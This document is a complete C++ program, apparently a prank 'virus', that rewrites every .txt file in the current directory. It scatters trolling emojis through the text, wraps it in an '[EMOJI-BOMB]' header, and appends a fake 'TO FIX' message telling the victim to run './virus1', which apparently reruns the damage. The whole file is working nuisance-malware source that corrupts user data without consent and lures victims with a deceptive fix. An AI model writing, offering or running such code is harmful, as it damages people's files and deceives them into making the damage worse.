#include <iostream>
#include <fstream>
#include <string>
#include <dirent.h>
using namespace std;

int main() {
    const string emojis[] = {"😂", "🤡", "💀", "🔥", "💩", "😈", "🤪", "🙃", "🐸", "😭"};
    const int numEmojis = sizeof(emojis) / sizeof(emojis[0]);
    const string header = "[EMOJI-BOMB]\n";
    const string footerMarker = "\n-----\n";

    DIR* dir = opendir(".");
    if (!dir) {
        cout << "Cannot open current directory.\n";
        return 1;
    }

    int seq = 0; // Cycles through trolling emojis in sequence

    struct dirent* entry;
    while ((entry = readdir(dir)) != nullptr) {
        string name = entry->d_name;

        // Only process .txt files
        if (name.size() < 4 || name.substr(name.size() - 4) != ".txt")
            continue;

        // Read entire file
        ifstream in(name);
        if (!in) continue;
        string content((istreambuf_iterator<char>(in)), istreambuf_iterator<char>());
        in.close();

        // Strip previous [EMOJI-BOMB] header (and any extra leading newlines) and footer
        if (content.find(header) == 0) {
            content = content.substr(header.size());
            while (!content.empty() && content[0] == '\n')
                content.erase(0, 1);
        }

        size_t footerPos = content.find(footerMarker);
        if (footerPos != string::npos)
            content = content.substr(0, footerPos);

        // Scan content:
        // 1. If an emoji is found, keep it and add the next emoji in sequence around it
        // 2. If a space is found, add the next emoji in sequence before the space
        string bombed;
        for (size_t i = 0; i < content.size(); ) {
            string matched;
            for (const string& e : emojis) {
                if (content.compare(i, e.size(), e) == 0) {
                    matched = e;
                    break;
                }
            }

            if (!matched.empty()) {
                bombed += matched;
                bombed += emojis[seq];
                seq = (seq + 1) % numEmojis;
                i += matched.size();
            } else if (content[i] == ' ') {
                bombed += emojis[seq];
                seq = (seq + 1) % numEmojis;
                bombed += ' ';
                i++;
            } else {
                bombed += content[i];
                i++;
            }
        }

        // Write bombed content + fake fix message
        ofstream out(name);
        if (!out) continue;
        out << header << bombed << footerMarker
            << "TO FIX: RUN THIS IN TERMINAL:\n"
            << "./virus1\n"
            << "-----\n";

        cout << "BOOM " << name << "\n";
    }

    closedir(dir);
    return 0;
}
